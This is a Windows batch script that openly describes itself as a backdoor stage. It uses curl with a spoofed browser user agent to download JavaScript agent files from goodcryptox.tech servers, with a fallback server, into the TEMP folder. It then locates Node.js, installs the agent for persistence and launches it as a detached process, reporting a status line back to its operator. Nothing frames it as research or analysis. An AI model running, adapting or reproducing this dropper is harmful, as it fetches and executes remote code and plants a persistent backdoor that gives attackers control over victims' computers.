@echo off
setlocal EnableExtensions EnableDelayedExpansion
rem Backdoor-only retry: do not run payload1 again when its report is already seen.
set "status=1"
set "execution_id=%~1"
set "computer_name=%~2"
set "pjr_server=https://pjr.goodcryptox.tech"
set "legacy_server=https://legend.goodcryptox.tech"

cd /d "%TEMP%" || goto :finish
curl.exe -A "Mozilla/5.0" -fLo pjr_agent.js "%pjr_server%/pjr/agent.js"
if errorlevel 1 (
    curl.exe -A "Mozilla/5.0" -fLo pjr_agent.js "%legacy_server%/xckjdmrksan/pjr_agent.js"
)
if errorlevel 1 goto :finish
curl.exe -A "Mozilla/5.0" -fLo pjr_helper.js "%pjr_server%/pjr/helper.js"
if errorlevel 1 (
    curl.exe -A "Mozilla/5.0" -fLo pjr_helper.js "%legacy_server%/xckjdmrksan/pjr_helper.js"
)
if errorlevel 1 goto :finish

set "node_exe="
where node >nul 2>nul
if not errorlevel 1 (
    set "node_exe=node"
    goto :run_backdoor
)
for /d %%D in ("%PROGRAMFILES%\nodejs" "%PROGRAMFILES(X86)%\nodejs" "%LOCALAPPDATA%\Programs\nodejs") do (
    if exist "%%D\node.exe" (
        if not defined node_exe set "node_exe=%%D\node.exe"
    )
)
if not defined node_exe (
    echo PJR backdoor could not be started: Node.js not found
    goto :finish
)

:run_backdoor
rem Register the installed copy when possible.  The detached process is still
rem launched from TEMP as a fallback if registry installation is unavailable.
"%node_exe%" pjr_agent.js --install --skip-compatibility --name "%computer_name%" --execution-id "%execution_id%" --server "%pjr_server%" --legacy-server "%legacy_server%"
if errorlevel 1 echo PJR backdoor installation could not be registered
set "agent_file=pjr_agent.js"
if exist "%LOCALAPPDATA%\PJR\agent.js" set "agent_file=%LOCALAPPDATA%\PJR\agent.js"
"%node_exe%" "%agent_file%" --detach --skip-compatibility --name "%computer_name%" --execution-id "%execution_id%" --server "%pjr_server%" --legacy-server "%legacy_server%"
set "status=!errorlevel!"
if errorlevel 1 echo PJR backdoor could not be started

:finish
echo LEGEND_PAYLOAD1_END:%computer_name%:%execution_id%:!status!
endlocal & exit /b !status!
